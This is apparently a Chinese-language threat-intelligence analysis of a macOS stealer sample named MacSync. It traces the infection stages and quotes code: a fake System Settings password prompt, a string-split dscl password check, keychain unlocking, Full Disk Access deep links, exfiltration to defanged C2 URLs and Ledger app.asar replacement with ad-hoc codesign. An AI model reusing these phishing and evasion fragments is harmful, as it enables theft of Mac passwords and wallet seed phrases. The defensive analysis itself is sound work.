# [sample] MacSync 三阶段 AppleScriptObjC 原生弹窗结合 TCC 深链与钱包篡改样本剖析

* **攻击类型**：macOS 密码框诱导 · AppleScriptObjC 原生 `NSAlert` 假系统设置密码框 + TCC 全盘访问引导深链 + Electron 桌面钱包 `app.asar` 本地篡改
* **活跃时间与地区**：2026 年 11 月 21 日 05:24:41 首次在野捕获（MalwareBazaar）· 面向 macOS 桌面及硬件加密钱包用户（本地归档实样，未披露具体受害区域与定量统计）
* **涉事软件与样本**：
  * **载荷文件名**：`stage3_93f095b96d96.applescript`（`106,016` 字节明文 AppleScriptObjC 源代码）
  * **恶意家族**：`MacSync`
  * **伪装与篡改目标**：假冒系统组件 `System Preferences` / `System Settings`（读取 `/System/Applications/System Settings.app` 等官方图标）；本地热替换 `Ledger Live.app`、`Ledger Wallet.app` 与 `Trezor Suite.app` 的 `app.asar`
  * **C2 基础设施**：钱包恶意 `app.asar` 拉取域 `hxxp://judism[.]com/ledger/<buildtxd>`；窃密数据外传端点 `hxxp://sandiegopartybusrentals[.]com/curl/28a0700d864a15f5bc551accd41342c59d881f7051555f3ca3a3a5403301628b`
  * **样本哈希**：SHA-256 `93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd`（对比 2026 初代同族参考样本 `593c2d77f1bf98f5beff03fc094b950e4e4d1c8a306397a7db1f18bda9b5c695`）
  * **本地样本路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_93f095b96d96_93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_93f095b96d962f0a.applescript`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与加载入场

* **行为序列与强迫交互**：
  1. 受害者在 macOS 端经 ClickFix 终端粘贴命令或假冒 DMG 安装包触发前两阶段加载器。
  2. 加载器落地或拉取本 `106,016` 字节明文三阶段脚本（`93f095b96d96`），交由系统 `osascript` 解析执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：原生 AppKit 假「System Preferences」密码框循环索密

* **行为序列与强迫交互**：
  1. 较 2026 初代样本（`42,537` B，使用传统 `display dialog ... with hidden answer`）升级，新版彻底弃用 `display dialog`，在 AppleScript 中直接引入 `Foundation` 与 `AppKit` 框架，调用 `NSApplicationActivationPolicyAccessory` 隐藏 Dock 图标并激活前台抢占焦点。
  2. 脚本创建原生 `NSAlert` 并嵌入 `NSSecureTextField` 密码框，直接从 `/System/Applications/System Settings.app` 等系统路径窃取官方齿轮图标（兜底使用 SF Symbol `"gearshape"`），并仅添加单按钮 `"Continue"` 剥离取消出口（部分同族变体先保留 `Cancel / OK` 伪双按钮以降低戒心，点击取消后循环重弹）。
  3. 脚本通过 ASCII 码数组解码函数 `fromCodes({...})` 还原弹窗标题与提示文案，规避纯字符串特征扫描。
  4. 用户输入密码后，函数 `checkvalid` 通过 5 变量拼接命令 `dscl . authonly <user> <pwd>` 在本机校验真伪；一旦为空或验证失败，立即重新进入 `repeat` 无限循环重弹（或递进报错提示），直至套取真实 macOS 开机口令。
* **真实诱骗原话 / 界面文案**：

> **【ASCII 解码还原的系统设置假密码框原话】**
> * 窗口标题：`"System Preferences"`（系统偏好设置）
> * 提示正文：`"You should update the settings to launch the application."`（您应更新设置以启动该应用程序。）
> * 确认按钮：`"Continue"`（继续）
>
> **【同序列双按钮初态与递进报错态参考文案】**
> * `"com.apple.audio.driver2 wants to make changes. Enter your password to allow this."`（com.apple.audio.driver2 想要进行更改。请输入您的密码以允许此操作。）
> * `"Incorrect password. Please try again. (4/10)"`（密码不正确。请重试。(4/10)）

![阶段 2 实景 1（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：`ensureFDA()` 轮询超时后，脚本紧接着通过 `AppleScriptObjC` 弹出置顶悬浮的 `NSAlert` + `NSSecureTextField` 假系统设置密码框，直接覆盖在刚刚打开的真实「System Settings」窗口正中，极具欺骗性](../../../../assets/samples/macos/93f095b96d96_sequoia_ai_step3.png)

![阶段 2 实景 2（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：向假密码框输入错误口令 `wrong123` 并回车后，5 变量拼接的 `dscl . authonly` 校验失败立即在 `0ms` 原位清空并重弹同款窗口（随后实测按 `Esc` 键同样无法退出单按钮强迫弹窗）](../../../../assets/samples/macos/93f095b96d96_sequoia_ai_step4.png)

#### 阶段 3：TCC 完全磁盘访问（Full Disk Access）独立悬浮引导与双版本深链

* **行为序列与强迫交互**：
  1. 取得真实开机口令后，模块 `askPlaque` 将内置 Base64 编码子脚本落地至 `/tmp/.fdaask-$$.as`，设置 `1200` 秒超长超时与 `NSFloatingWindowLevel` 置顶悬浮，并借用 `/System/Applications/System Settings.app` 图标弹出独立引导窗。
  2. 诱导用户点击 `"Continue"` 后，脚本连续执行两条跨 macOS 版本的系统设置深链，强行将用户跳转至隐私设置中的「完全磁盘访问权限」开关页面：
     * macOS Sequoia 15+：`open "x-apple.systempreferences:com.apple.settings.PrivacySecurity.extension?Privacy_AllFiles"`
     * 旧版 macOS：`open "x-apple.preference.security?Privacy_AllFiles"`
* **真实诱骗原话 / 界面文案**：

> **【TCC 完全磁盘访问悬浮引导窗原话】**
> * 标题：`"Full Disk Access"`（完全磁盘访问权限）
> * 正文：`"Terminal needs Full Disk Access. Click Continue to open Settings. Turn on Terminal in the list. If Terminal is not there, click + and add it."`（终端需要完全磁盘访问权限。点击“继续”以打开设置。在列表中开启“终端”。如果列表中没有“终端”，请点击 + 号将其添加。）
> * 按钮：`"Continue"`（继续）

![阶段 3 实景 1（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：脚本启动检测到缺乏完全磁盘访问权限后，先调用 `askFDASwitch()` 借 `System Settings.app` 官方齿轮图标弹出无取消键单按钮 `Full Disk Access` 置顶引导窗](../../../../assets/samples/macos/93f095b96d96_sequoia_ai_step1.png)

![阶段 3 实景 2（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：点击 `Continue` 后立即执行 `x-apple.systempreferences:com.apple.settings.PrivacySecurity.extension?Privacy_AllFiles` 深链，直接跳转至 macOS Sequoia 系统设置「Full Disk Access」授权页并进入 180 秒轮询等待](../../../../assets/samples/macos/93f095b96d96_sequoia_ai_step2.png)

#### 阶段 4：钥匙串静默解锁、文件枚举与数据外传

* **行为序列与强迫交互**：
  1. 凭借套取的开机口令执行 `security unlock-keychain -p <pwd>`，并运行内嵌 Ruby 辅助脚本（源码注释直引 Apple SPI `SecKeychainItemSetAccessWithPassword` 以静默导出 `login.keychain` ACL），全量拷贝 `~/Library/Keychains/*.keychain-db`、Chrome 凭据与备忘录数据。
  2. 调用 `do shell script "/usr/bin/mdls -name kMDItemFSSize -raw "` 等 `filesizer`/`mkdir`/`writeText`/`readwrite` 例程枚举目标文件大小并打包。
  3. 收集的文件与钱包数据通过 C2 端点 `hxxp://sandiegopartybusrentals[.]com/curl/28a0700d864a15f5bc551accd41342c59d881f7051555f3ca3a3a5403301628b` 外传。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（后台静默执行）。

#### 阶段 5：本地 Electron 硬件钱包 `app.asar` 篡改与二次助记词收割

* **行为序列与强迫交互**：
  1. 样本主动扫描 `/Applications/` 目录，检查是否安装 `Ledger Live.app`、`Ledger Wallet.app` 与 `Trezor Suite.app`。
  2. 一旦命中，即从 C2 `hxxp://judism[.]com/ledger/<buildtxd>` 下载恶意 `app.asar` 与 `Info.plist`，直接覆写 `/Applications/Ledger Live.app/Contents/Resources/app.asar` 并执行 `codesign -f -s - "/Applications/Ledger Live.app"` 进行 Ad-Hoc 自签重封。
  3. 受害者下次正常启动桌面硬件钱包客户端时，即在真应用入口内落入恶意加载的假助记词恢复表单，被盗取冷钱包 24 词恢复短语。
* **真实诱骗原话 / 界面文案**：

> **【篡改后钱包助记词钓鱼页参考文案】**
> * `"Enter your recovery phrase"`（输入您的恢复短语）
> * `"Your recovery phrase is the secret list of words that you backed up when you first set up your Ledger device. Ledger does not keep a copy of your recovery phrase."`（您的恢复短语是您在首次设置 Ledger 设备时备份的秘密词组列表。Ledger 不会保留您恢复短语的副本。）

![阶段 5 实景（同家族硬件钱包助记词界面参照）：篡改本地钱包后诱导输入 24 词助记词的恢复页面，标题为 Enter your recovery phrase](../../../../assets/samples/macos/ref_lab_huntress_macsync_ledger_seed.png)

---

### 真实样本静态逆向与代码对抗特征

* **载体形态与框架声明**：
  * 文件头魔数 `75 73 65 20 41 70 70 6c`（ASCII `"use Appl"`），为 `106,016` 字节明文 AppleScriptObjC 源文本（非编译字节码），开头声明 `use AppleScript version "2.4"`、`use framework "Foundation"`、`use framework "AppKit"`。
* **原生 AppKit 假密码框核心代码（提取自 `93f095b9` 源码）**：
```applescript
on askPass(ttl, msg)
    set NSApp to current application's NSApplication's sharedApplication()
    NSApp's setActivationPolicy:(current application's NSApplicationActivationPolicyAccessory)
    NSApp's activateIgnoringOtherApps:true
    set alert to current application's NSAlert's alloc()'s init()
    alert's setMessageText:ttl
    alert's setInformativeText:msg
    alert's addButtonWithTitle:"Continue" -- 仅设单按钮，彻底剥离 Cancel 取消出口
    set ws to current application's NSWorkspace's sharedWorkspace()
    repeat with p in {"/System/Applications/System Settings.app", "/Applications/System Settings.app",
                      "/System/Applications/System Preferences.app", "/Applications/System Preferences.app"}
        set icn to ws's iconForFile:(p as text) -- 直接读取官方系统设置图标
    end repeat
    -- 兜底加载系统 SF Symbol "gearshape"
    set box to current application's NSSecureTextField's alloc()'s initWithFrame:(...)
```
* **字符串与命令拼接反检测手法**：
  * **ASCII 码还原**：`ttl = fromCodes({83,121,115,116,101,109,32,80,114,101,102,101,114,101,110,99,101,115})`；`msg = fromCodes({89,111,117,32,115,104,111,117,108,100,...})`。
  * **5 变量拆分 `dscl` 口令验证（`checkvalid`）**：
```applescript
set a to "d"; set b to "scl"; set c to " . "; set d to "auth"; set e to "only "
set r to do shell script (a & b & c & d & e) & quoted form of username & space & quoted form of password_entered
```
* **Keychain 静默导出与文件枚举命令**：
  * 内嵌 Ruby 解密/ACL 导出注释：`# SPI: SecKeychainItemSetAccessWithPassword — Apple: "it will not prompt the user."`、`Open login.keychain genp decrypt/export ACL using the keychain password.`
  * 磁盘枚举命令：`do shell script "/usr/bin/mdls -name kMDItemFSSize -raw "`。
* **Electron `app.asar` 热替换与自签重封命令**：
```bash
codesign -f -s - "/Applications/Ledger Live.app"
```
* **TCC 双版本深链目标**：
  * `x-apple.systempreferences:com.apple.settings.PrivacySecurity.extension?Privacy_AllFiles`
  * `x-apple.preference.security?Privacy_AllFiles`

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 本篇为本地实样独立逆向档案，暂无外部权威网页报告链接（关联事件档案见同目录 `[事件] Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场.md`）。
  * 样本源码内嵌关联远程 URL（已去活处理）：`hxxp://judism[.]com/ledger/<buildtxd>`、`hxxp://sandiegopartybusrentals[.]com/curl/28a0700d864a15f5bc551accd41342c59d881f7051555f3ca3a3a5403301628b`。
* **真实下载样本**：
  * **来源平台**：MalwareBazaar（本地实测在野样本归档）
  * **完整 SHA-256**：`93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd`
  * **本地样本总库路径**：
    * `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_93f095b96d96_93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.zip`
    * `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_93f095b96d962f0a.applescript`
